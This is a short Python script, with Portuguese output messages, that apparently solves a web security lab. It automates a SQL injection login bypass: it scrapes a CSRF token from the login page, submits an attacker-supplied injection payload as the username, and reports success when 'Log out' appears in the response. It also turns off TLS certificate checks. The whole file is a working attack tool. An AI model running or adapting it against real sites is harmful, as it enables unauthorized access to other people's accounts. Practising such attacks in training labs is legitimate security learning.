import requests, sys, urllib3
from bs4 import BeautifulSoup

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

def get_csrf_token(s, url):
    r = s.get(url, verify=False)
    soup = BeautifulSoup(r.text, 'html.parser')
    csrf_token = soup.find('input')['value']
    return csrf_token

def exploit_sql(s, url, payload):
    csrf = get_csrf_token(s, url)
    data = {"csrf":csrf, "username":payload, "password":"pass"}
    r = s.post(url, data=data, verify=False)
    resp = r.text
    if "Log out" in resp:
        return True
    else:
        return False

if __name__ == '__main__':
    try:
        url = sys.argv[1].strip()
        sqli_payload = sys.argv[2]
    except IndexError:
        print("[-] Usage %s <url> <payload>" % sys.argv[0])

    s = requests.Session()

    if (exploit_sql(s, url, sqli_payload)):
        print("[+]SQLInjection: Logado com sucesso!")
    else:
        print("[-]SQLInjection: Nao foi possivel realizar a injecao de sql")

